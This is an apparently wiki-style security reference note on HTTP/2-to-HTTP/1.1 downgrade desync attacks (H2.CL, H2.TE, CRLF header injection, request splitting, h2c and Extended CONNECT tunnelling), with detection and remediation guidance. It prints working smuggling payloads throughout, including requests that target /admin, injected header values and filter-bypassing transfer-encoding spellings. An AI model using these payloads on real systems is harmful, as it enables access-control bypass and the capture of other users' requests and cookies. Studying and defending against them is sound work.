# HTTP-2 Desync Attacks

HTTP/2 was supposed to end request smuggling by making message length explicit in the protocol's binary framing, and it does — right up until a front-end downgrades the request back into HTTP/1.1 text and re-invents the ambiguity it had just removed.

> [!warning] Authorised use only
> Every technique on this page corrupts requests belonging to other users of the target by design. Run it only against systems you own or hold **explicit written authorisation** to test, with request smuggling named in the scope. Unauthorised desync testing is a criminal offence in most jurisdictions and reliably causes outages.

---

## Overview

In HTTP/1.1, "where does this request end?" is answered by *text in the headers* — `Content-Length` or `Transfer-Encoding: chunked`. Two hops can read the same bytes and disagree, and that disagreement is the whole of [[HTTP-Request-Smuggling]]. HTTP/2 answers the same question with a **9-byte binary frame header** preceding every frame:

```text
+-----------------------------------------------+
|                 Length (24)                   |   <- payload length, in octets
+---------------+---------------+---------------+
|   Type (8)    |   Flags (8)   |
+-+-------------+---------------+-------------------------------+
|R|                 Stream Identifier (31)                      |
+=+=============================================================+
|                   Frame Payload (0...)                      ...
+---------------------------------------------------------------+
```

A request is a `HEADERS` frame (carrying HPACK-compressed pseudo-headers `:method`, `:path`, `:scheme`, `:authority` plus normal headers) followed by zero or more `DATA` frames. The request body ends when a frame arrives with the `END_STREAM` flag set. The body length is therefore the **sum of the DATA frame Length fields** — a number the sender cannot lie about, because the receiver uses it to find the next frame boundary on the wire.

This is the key insight, and it cuts both ways:

> [!note] Why HTTP/2 removes the ambiguity
> There is exactly **one** authority on message length in HTTP/2 — the frame `Length` field — and it is *structural*. If you claimed a different length, the parser would lose frame sync and the connection would be torn down with a `PROTOCOL_ERROR`. A `content-length` header is permitted, but RFC 9113 §8.1.1 requires it to *match* the DATA total, and `transfer-encoding` is forbidden outright with no exception (§8.2.2 — the field that keeps a narrow `trailers`-only exception is `TE`, a different header). Headers are HPACK-encoded name/value pairs with explicit lengths, so a `\r\n` inside a value is just two bytes of data — it cannot split a header.

RFC 9113 §8.1.1 also requires an intermediary translating HTTP/2 to HTTP/1.1 to ensure the resulting message is well formed. **Downgrade is where that promise is broken.** Almost every CDN, WAF and load balancer terminates HTTP/2 at the edge and speaks HTTP/1.1 to a legacy origin, which means *re-serialising* the structured h2 request back into text:

```text
Client  --HTTP/2 (binary, length-prefixed)-->  Front-end  --HTTP/1.1 (text, CRLF)-->  Back-end
                                                    ^
                                        the request is re-typed here
```

At that moment the front-end must invent a framing header. Two mistakes are common: it **copies the attacker's `content-length`** instead of recomputing it from the DATA total (**H2.CL**), or it **copies the attacker's `transfer-encoding`** instead of rejecting it (**H2.TE**). And because `\r\n` is inert data in HTTP/2 but structural in HTTP/1.1, any CR/LF the front-end fails to reject becomes a real delimiter after serialisation — **header injection and request splitting**.

The vulnerable component is always the **downgrade point**, never HTTP/2 itself.

---

## H2.CL — smuggling a lying `content-length`

The client sends a valid HTTP/2 request whose DATA frames carry more bytes than the `content-length` header it also supplies. A compliant front-end rejects the mismatch; a vulnerable one forwards `Content-Length: 0` while writing all the DATA bytes onto the HTTP/1.1 socket.

```text
:method     POST
:path       /
:authority  vulnerable-website.com
content-length  0

GET /admin HTTP/1.1
Host: vulnerable-website.com
Content-Length: 10

x=
```

After downgrade, the back-end reads this off the socket:

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 0

GET /admin HTTP/1.1
Host: vulnerable-website.com
Content-Length: 10

x=
```

The back-end honours `Content-Length: 0`, considers the `POST /` complete with an empty body, and finds `GET /admin HTTP/1.1` in its buffer as the start of the *next* request on that pooled connection. The front-end only ever saw a `POST /`. H2.CL is normally the highest-impact variant because the smuggled prefix is a complete, attacker-authored request.

James Kettle's *HTTP/2: The Sequel is Always Worse* documents this against Netflix's edge, with the smuggled body reading `abcdGET /n HTTP/1.1 / Host: 02.rs?x.netflix.com / Foo: bar`. The underlying Netty defect is **CVE-2021-21295** (CVSS v3.1 base 5.9, `AV:N/AC:H/PR:N/UI:N/S:U/C:N/I:H/A:N`, CWE-444, published 2021-03-09), described by NVD as a failure of `Http2MultiplexHandler` to validate `Content-Length` when converting HTTP/2 to HTTP/1.1 objects, fixed in Netty 4.1.60.Final. That attack-chain framing is Kettle's analysis, not the advisory's wording.

---

## H2.TE — smuggling a forbidden `transfer-encoding`

RFC 9113 forbids `transfer-encoding` in HTTP/2 messages, so a well-behaved front-end must reject the request. Some do not — they treat it as an ordinary header and copy it into the downgraded HTTP/1.1 request, where the back-end honours it.

```text
:method     POST
:path       /
:authority  vulnerable-website.com
transfer-encoding  chunked

0

SMUGGLED
```

Downgraded, with a front-end-computed `Content-Length`:

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED
```

If the back-end prefers `Transfer-Encoding` it stops at the `0\r\n\r\n` terminator and leaves `SMUGGLED` as a prefix — the [[CL.TE-Request-Smuggling]] shape. If it prefers `Content-Length` you get the [[TE.CL-Request-Smuggling]] shape. Which one you land in depends on the origin's parser, so probe both.

Kettle's research reports AWS Application Load Balancer as having failed to strip `transfer-encoding` on downgrade. ALB is a managed service fixed server-side, with no version number to check — which is precisely why h2 downgrade bugs are hard to inventory.

---

## CRLF injection in header values

In HTTP/2, a header is a length-prefixed name/value pair. `foo: bar\r\nTransfer-Encoding: chunked` is **one** header whose value happens to contain two control characters. RFC 9113 §8.2.1 requires a receiver to treat a field value containing CR, LF or NUL as malformed — but a front-end that skips that check and concatenates the value into an HTTP/1.1 header block produces **two** headers:

```text
:method     POST
:path       /
:authority  vulnerable-website.com
foo         bar\r\ntransfer-encoding: chunked

0

SMUGGLED
```

Serialises to:

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Foo: bar
Transfer-Encoding: chunked
Content-Length: 13

0

SMUGGLED
```

This is the h2 route to H2.TE on a front-end that filters a literal `transfer-encoding` header but not one hidden inside another header's value. Kettle documents this against the Netlify CDN. The primitive is classic [[CRLF-injection]] — only the injection point moved from a URL parameter to an HPACK field value.

> [!tip] Your HTTP/2 client will fight you
> `curl`, `requests`, `hyper` and most other libraries enforce the CR/LF prohibition and refuse to emit these headers. You need a tool that writes raw frames: Burp Repeater with **Inspector → "Allow HTTP/2 ALPN override"** and the raw HTTP/2 tab, or Turbo Intruder's `Engine.BURP2`. See [[Request-Smuggling-Tooling]].

---

## HTTP/2 request splitting

Take CRLF injection one step further and inject a *complete* request, not just a header. Because the front-end strips `:authority` and replaces it with a fresh `Host` header on the downgraded request, the split-off second request would otherwise arrive with no `Host` at all — so you must supply one inside the injected text.

```text
:method     GET
:path       /
:authority  vulnerable-website.com
foo         bar\r\n\r\nGET /admin HTTP/1.1\r\nHost: vulnerable-website.com\r\nX-Ignore: x
```

After downgrade the back-end reads two complete requests off one socket:

```http
GET / HTTP/1.1
Host: vulnerable-website.com
Foo: bar

GET /admin HTTP/1.1
Host: vulnerable-website.com
X-Ignore: x
```

The front-end sent one request and expects **one** response; the back-end produces **two**. The surplus sits at the head of the connection's response queue and is handed to whoever asks next — the direct route into [[Exploiting-Request-Smuggling|response queue poisoning]]. Kettle reports exactly this against `ecosystem.atlassian.net`, where users were persistently served the previous user's response including `Set-Cookie` headers.

`X-Ignore: x` is not decorative: it absorbs whatever the front-end appends after your injected text (its own `Host`, `X-Forwarded-For`) so those lines land in a header you do not care about instead of corrupting the request line.

---

## Request-line injection via `:method` and `:path`

The pseudo-headers are the raw material of the HTTP/1.1 request line. A downgrade layer that concatenates them without re-validating for spaces or CR/LF lets you rewrite the request line itself:

```text
:method     GET /admin HTTP/1.1\r\nHost: internal\r\nX-Ignore: x
:path       /
:authority  vulnerable-website.com
```

Even a space alone defeats path-based proxy rules — a `:method` of `GET /admin` serialises to `GET /admin / HTTP/1.1`, which a rule matching the *forwarded path* may evaluate differently from the origin's router. Apache httpd's `mod_proxy` was affected: **CVE-2021-33193** (CVSS v3.1 base 7.5, `AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:N`, published 2021-08-16), described by NVD as "A crafted method sent through HTTP/2 will bypass validation and be forwarded by mod_proxy, which can lead to request splitting or cache poisoning", affecting Apache HTTP Server 2.4.17 through 2.4.48. NVD classifies it as NVD-CWE-Other rather than CWE-444.

---

## h2c smuggling — tunnelling past the front-end entirely

`h2c` is HTTP/2 over cleartext TCP rather than TLS ALPN. The technique below uses the HTTP/1.1 `Upgrade`-based bootstrap (`Connection: Upgrade`, `Upgrade: h2c`, `HTTP2-Settings`) — the original RFC 7540 mechanism. RFC 9113 §3.1 has since deprecated this path in favour of "prior knowledge" bootstrapping (see [[HTTP-2-Protocol-Fundamentals]]), but real intermediaries still implement it for backward compatibility, which is exactly why it remains exploitable in practice. `Connection` and `Upgrade` are **hop-by-hop** headers: a proxy is required to consume them, not forward them. A reverse proxy that blindly passes them to the origin lets the client complete an h2c handshake *with the back-end*, through the proxy, which then degrades to a dumb TCP relay for the rest of the connection.

```http
GET / HTTP/1.1
Host: vulnerable-website.com
Connection: Upgrade, HTTP2-Settings
Upgrade: h2c
HTTP2-Settings: AAMAAABkAARAAAAAAAIAAAAA

```

A successful upgrade returns:

```http
HTTP/1.1 101 Switching Protocols
Connection: Upgrade
Upgrade: h2c

```

Every request you then multiplex over the tunnel reaches the origin **without ever being parsed by the front-end** — no WAF rules, no path-based access control, no header rewriting, no rate limiting. Unlike the other variants this is not a parser differential but a routing failure, closer in impact to [[Routing-Based-SSRF]] than to classic smuggling. It also does not corrupt other users' requests, making it comparatively safe to test. `h2csmuggler` automates it — see [[Request-Smuggling-Tooling]].

---

## Prior art: Emil Lerner's `http2smugl` (2021)

Independently of Kettle's paper, Emil Lerner (@neex) presented *HTTP Request Smuggling via Higher HTTP Versions* at PHDays 2021, releasing a dedicated scanner — **`http2smugl`** — built on its own custom HTTP/2 stack specifically so it could emit the malformed frames a conformant client library refuses to send. The talk catalogues the same downgrade root cause from an independent angle and names six distinct conversion-bug shapes:

1. **`content-length` under-declared against the real DATA total** — the H2.CL shape above, with a small `content-length: 1` masking a longer smuggled body.
2. **`content-length` dropped entirely on downgrade** — a body-bearing `GET` loses its length header altogether, so the body falls through as a second request line.
3. **`content-length` and `transfer-encoding` both surviving downgrade** — the two disagree exactly as in the HTTP/1.1 CL.TE/TE.CL family.
4. **Newlines injected directly into an HPACK header name or value** — the same CRLF-injection primitive documented above.
5. **Weak `transfer-encoding` name normalisation** — three concrete bypass spellings: a trailing space before the colon (`transfer-encoding : chunked`), an underscore substituted for the hyphen (`transfer_encoding: chunked`), and mixed case (`transfer-encoding: chunKed`) — each defeating a front-end that only recognises the exact canonical spelling.
6. **RFC 8441 Extended CONNECT abuse** — a `CONNECT` request carrying the `:protocol` pseudo-header, which an intermediary translates into an HTTP/1.1 `Upgrade` request; the resulting `Connection: upgrade` / `Upgrade: websocket` text can itself carry a smuggled second request.

Lerner's deck names specific implementations found vulnerable to individual variants: **Varnish** (newline injection via variant 4), **HAProxy** and **nghttp2** (the RFC 8441 CONNECT/`:protocol` flaw), and **H2O** (an HTTP/3 analogue of variant 3, showing the bug class is not confined to HTTP/2). He also documents request theft as a distinct outcome from H2.CL/H2.TE: because "most frameworks are OK with newlines in forms," a victim's smuggled request — cookie header included — survives intact as form data an attacker can read back from a comment or profile field, the same capture primitive covered in [[Exploiting-Request-Smuggling]].

> [!note] An open detection gap the author flags
> Lerner's own detection techniques (a hang-based probe and two chunked/content-length parsing probes) only fire when the **back-end** ends up expecting *more* data than the front-end sent. He explicitly notes the reverse case — where exploitation is possible but the back-end reads *less* — has no reliable detection method in the talk. Treat a clean result from timing-based probing as inconclusive for that direction, not as proof of safety.

`http2smugl` is a specialised alternative to the tools in [[Request-Smuggling-Tooling]] when you need to test the header-normalisation and CONNECT-abuse variants specifically. See [github.com/neex/http2smugl](https://github.com/neex/http2smugl).

---

## HTTP/2 Extended CONNECT tunnelling

RFC 8441 *Extended CONNECT* adds a `:protocol` pseudo-header so a single HTTP/2 stream can be upgraded in place — originally specified for WebSockets, and later reused by RFC 9298 (UDP tunnelling) and RFC 9484 (proxying raw IP). The security-relevant difference from HTTP/1.1 `CONNECT` is scope: an HTTP/1.1 `CONNECT` hands a proxy an entire TCP connection to blindly relay, but an HTTP/2 Extended CONNECT tunnel lives on **one stream** of a multiplexed connection — so a single connection to a permissive proxy can carry many simultaneous tunnels, each addressed independently and none of them visible as a distinct TCP connection to network-level inspection.

@flomb's *Playing with HTTP/2 CONNECT* (2025) builds a Go tool — **`http2ConnTun`** ([github.com/fl0mb/HTTP2-CONNECT-Tunnel](https://github.com/fl0mb/HTTP2-CONNECT-Tunnel)) — on `golang.org/x/net/http2`, opening a CONNECT stream per target with a `HEADERS` frame shaped like:

```text
:method     CONNECT
:authority  10.0.1.50:8080
```

sent with `EndHeaders: true` and `EndStream: false` so the stream stays open for data, then wraps the resulting stream in a type satisfying Go's `net.Conn` so ordinary TLS or HTTP/1.1 traffic can be layered over it. Applied to internal port scanning, the technique opens one CONNECT stream per candidate `ip:port` on odd-numbered client-initiated stream IDs, sends no `DATA` frames, and reads only the response: a `HEADERS` frame with `:status 200` means the tunnel succeeded (the port is open and the proxy allowed it); a `:status 503` followed by an error-message `DATA` frame and an `RST_STREAM` — the author calls this combination the most reliable failure signal — means it did not, with the specific error varying by proxy (Envoy returns `CONNECT_ERROR`, Apache `NO_ERROR`).

> [!warning] This is HTTP/2's own equivalent of h2c smuggling — test it as an authorised routing-abuse check, not a passive scan
> A proxy honouring Extended CONNECT for arbitrary internal `:authority` targets is doing exactly what [[#h2c smuggling — tunnelling past the front-end entirely|h2c smuggling]] does above: routing attacker traffic to hosts the proxy was never meant to reach, invisibly to any inspection sitting in front of it. The write-up demonstrated the mechanism against **Envoy** (`connect_matcher` + dynamic forward proxy, `allow_connect: true`) and **Apache httpd** (`mod_proxy_connect` with `Protocols h2c` and `AllowCONNECT`) in a lab configuration — confirm your target actually permits Extended CONNECT to arbitrary authorities before treating this as a finding, and get explicit written authorisation naming internal-network reachability testing.

Unlike h2c smuggling's Upgrade-header abuse, this uses HTTP/2 natively — no protocol downgrade is involved, so it is not a parser differential in the sense the rest of this note covers. It is included here because it shares the same practical outcome (an unauthorised tunnel through a proxy to an internal host) and the same tooling gap: `curl`, standard HTTP/2 client libraries, and most HTTP proxy tools have no built-in way to issue raw Extended CONNECT streams, so a purpose-built tool like `http2ConnTun` — or Burp's raw HTTP/2 support, see [[Request-Smuggling-Tooling]] — is required to reproduce it.

---

## Impact

| Variant | Requires | Primitive gained | Typical severity |
| --- | --- | --- | --- |
| H2.CL | Front-end reuses client `content-length` on downgrade | Full attacker-authored request prefix on a shared connection | Critical |
| H2.TE | Front-end forwards `transfer-encoding` on downgrade | CL.TE- or TE.CL-shaped prefix | Critical |
| CRLF in header value | Front-end does not reject CR/LF in HPACK values | Arbitrary header injection into the downgraded request | High → Critical |
| Request splitting | CRLF injection plus a supplied `Host` | Second complete request; response queue desync | Critical |
| Request-line injection | Front-end trusts `:method` / `:path` verbatim | Proxy rule bypass, cache poisoning | High |
| h2c smuggling | Proxy forwards hop-by-hop `Upgrade` | Unfiltered tunnel to the origin | High → Critical |
| `transfer-encoding` name normalisation (Lerner) | Front-end matches only the canonical header spelling | H2.TE via a bypass spelling | Critical |
| Extended CONNECT tunnelling (flomb) | Proxy honours `:protocol`/CONNECT to arbitrary internal authorities | Internal port reachability, unfiltered tunnel per stream | High → Critical |

Downstream chains are identical to the HTTP/1.1 family: front-end control bypass, capture of other users' requests, response queue poisoning, and [[Web-Cache-Poisoning]]. See [[Exploiting-Request-Smuggling]].

---

## Detection

**Offensive.** Read the safety rules in [[Detecting-Request-Smuggling]] first — h2 desync probes corrupt shared connections exactly like h1 probes do. Then, in ascending order of risk:

1. **Confirm a downgrade is happening.** No downgrade, no h2 desync surface. Look for `HTTP/1.1` artefacts in error pages, or reflected `Via` / `X-Forwarded-*` headers the front-end added. Burp's **HTTP Request Smuggler** reports downgrade behaviour directly.
2. **Probe `h2c`** with the `Upgrade` request above — a `101 Switching Protocols` from a host whose edge should not offer cleartext h2 is conclusive and harms nothing.
3. **Probe CR/LF acceptance** with a harmless split: inject `foo: bar\r\nx-probe: 1` and check whether the application reflects `x-probe` as a distinct header. Safe, because it desyncs nothing.
4. **Probe H2.CL** by sending `content-length: 0` with a body. A validating front-end returns `400`; a vulnerable one produces a timing anomaly or a differential response on a follow-up request. This one *can* corrupt a victim — treat it as destructive.

**Defensive.** Instrument the downgrade layer; it is the only place the evidence exists.

- Alert on any inbound HTTP/2 request carrying `transfer-encoding`, or a `content-length` disagreeing with the DATA frame total — protocol violations with no legitimate cause.
- Alert on CR, LF or NUL in any HPACK-decoded field name or value, on whitespace/CRLF in `:method`, and on an origin-form `:path` not beginning with `/`.
- Log a **per-connection request count on both sides of the downgrade** and alarm when the back-end processes more logical requests than the front-end forwarded. This one signal catches every splitting variant.
- Alert on `Upgrade: h2c` / `Connection: Upgrade` reaching an origin that should never see them.
- Watch for `Set-Cookie` on responses to requests that did not authenticate — the fingerprint of response queue poisoning.

---

## Remediation

- **Run HTTP/2 end to end.** No downgrade point means no h2 desync surface at all. This is the only fix that removes the class rather than patching instances of it.
- **Recompute framing at the downgrade, never copy it.** The serialised HTTP/1.1 request's `Content-Length` must be derived from the actual DATA frame total. Client-supplied `content-length` is input to be validated, not a value to forward.
- **Reject rather than sanitise.** Per RFC 9113 §8.1.1 / §8.2.1, answer `400` (or `PROTOCOL_ERROR`) to any h2 request containing `transfer-encoding`, a mismatched `content-length`, CR/LF/NUL in a field name or value, whitespace in `:method`, or a connection-specific header. Stripping the bad header hides the attacker's intent and often leaves a second parser differential behind.
- **Re-validate `:method`, `:path` and `:authority`** against the HTTP/1.1 grammar at serialisation time, before writing the request line.
- **Never forward hop-by-hop headers.** `Connection`, `Upgrade`, `Keep-Alive`, `Proxy-Authorization`, `TE`, `Trailer` and `Transfer-Encoding` must be consumed at each hop; explicitly disable cleartext h2 upgrade towards the origin (in nginx, `proxy_set_header Connection ""` and `Upgrade ""` unless WebSockets genuinely need them).
- **Do not build proxy authorisation rules on the request line.** Edge path/method rules are bypassed by request-line injection; enforce authorisation at the origin.
- **Patch the downgrade component and track its advisories** — every known instance of this class is a vendor bug in a specific gateway (Netty, Apache `mod_proxy`, managed CDN/ALB implementations). Inventory every h2-terminating hop.
- **Constrain the blast radius.** Shorten back-end connection reuse where throughput allows, and close the connection on any parse anomaly rather than attempting recovery.

---

## References

- PortSwigger Web Security Academy — [Advanced request smuggling and HTTP/2-exclusive vulnerabilities](https://portswigger.net/web-security/request-smuggling/advanced)
- PortSwigger Research — James Kettle, [HTTP/2: The Sequel is Always Worse](https://portswigger.net/research/http2) (2021) — origin of H2.CL, H2.TE, h2 request splitting and the Netflix / AWS ALB / Netlify / Atlassian case studies
- Emil Lerner (@neex) — [HTTP Request Smuggling via Higher HTTP Versions](https://www.slideshare.net/neexemil/http-request-smuggling-via-higher-http-versions), PHDays 2021 — the six-way conversion-bug taxonomy and `http2smugl`
- [neex/http2smugl](https://github.com/neex/http2smugl) — Lerner's HTTP/2 desync scanner, built on a custom h2 stack
- @flomb — [Playing with HTTP/2 CONNECT](https://blog.flomb.net/posts/http2connect/) (2025) — Extended CONNECT tunnelling and internal port scanning
- [fl0mb/HTTP2-CONNECT-Tunnel](https://github.com/fl0mb/HTTP2-CONNECT-Tunnel) — `http2ConnTun`, the tool released with the flomb write-up
- BishopFox — Jake Miller, [h2c Smuggling: Request Smuggling Via HTTP/2 Cleartext](https://bishopfox.com/blog/h2c-smuggling-request-smuggling-via-http-2-cleartext-h2c)
- RFC 9113 — HTTP/2 (§4 frame format, §8.1.1 malformed messages and `content-length`, §8.2.1 field validity, §8.2.2 connection-specific header fields and the `TE: trailers` exception, §3.1 the deprecated `h2c` Upgrade bootstrap, §11.2 its IANA token registration) — see [[HTTP-2-Protocol-Fundamentals]] for the framing and pseudo-header background this note assumes
- RFC 9112 — HTTP/1.1 (§6 message body length, §7.6.1 hop-by-hop connection options)
- RFC 8441 — Bootstrapping WebSockets with HTTP/2 (Extended CONNECT, `:protocol` pseudo-header)
- RFC 9298 — Proxying UDP in HTTP; RFC 9484 — Proxying IP in HTTP — later Extended CONNECT applications
- NVD — [CVE-2021-21295](https://nvd.nist.gov/vuln/detail/CVE-2021-21295) (Netty HTTP/2 → HTTP/1.1 `Content-Length` validation)
- NVD — [CVE-2021-33193](https://nvd.nist.gov/vuln/detail/CVE-2021-33193) (Apache httpd `mod_proxy` crafted HTTP/2 method)
- CWE-444 — [Inconsistent Interpretation of HTTP Requests](https://cwe.mitre.org/data/definitions/444.html); OWASP WSTG-INPV-15, Testing for HTTP Splitting/Smuggling

## Related

- [[HTTP-Request-Smuggling]] — the hub note for the whole desync family and the HTTP/1.1 framing root cause.
- [[CL.TE-Request-Smuggling]] — the HTTP/1.1 shape that H2.CL reproduces after downgrade.
- [[TE.CL-Request-Smuggling]] — the alternative shape H2.TE can land in depending on the origin's parser.
- [[TE.TE-Request-Smuggling]] — header obfuscation, the HTTP/1.1 analogue of hiding `transfer-encoding` inside an h2 field value.
- [[Detecting-Request-Smuggling]] — safe probing methodology; read its warnings before testing any of this.
- [[Exploiting-Request-Smuggling]] — turning an h2 desync into control bypass, request capture or response queue poisoning.
- [[Request-Smuggling-Tooling]] — Burp HTTP Request Smuggler, Turbo Intruder and `h2csmuggler`.
- [[Request-Tunnelling]] — extracting the smuggled response when the front-end does not reuse back-end connections.
- [[CRLF-injection]] — the same injection primitive, applied to HPACK field values instead of URL parameters.
- [[Routing-Based-SSRF]] — the closest analogue to h2c tunnelling, where the proxy is tricked into reaching internal hosts.
- [[HTTP-Host-Header-Attacks]] — sibling parser-differential family sharing the "ambiguity is the vulnerability" root cause.
- [[HTTP-2-Protocol-Fundamentals]] — the frame header format, HPACK pseudo-headers and structural message-length rules every variant on this page assumes.
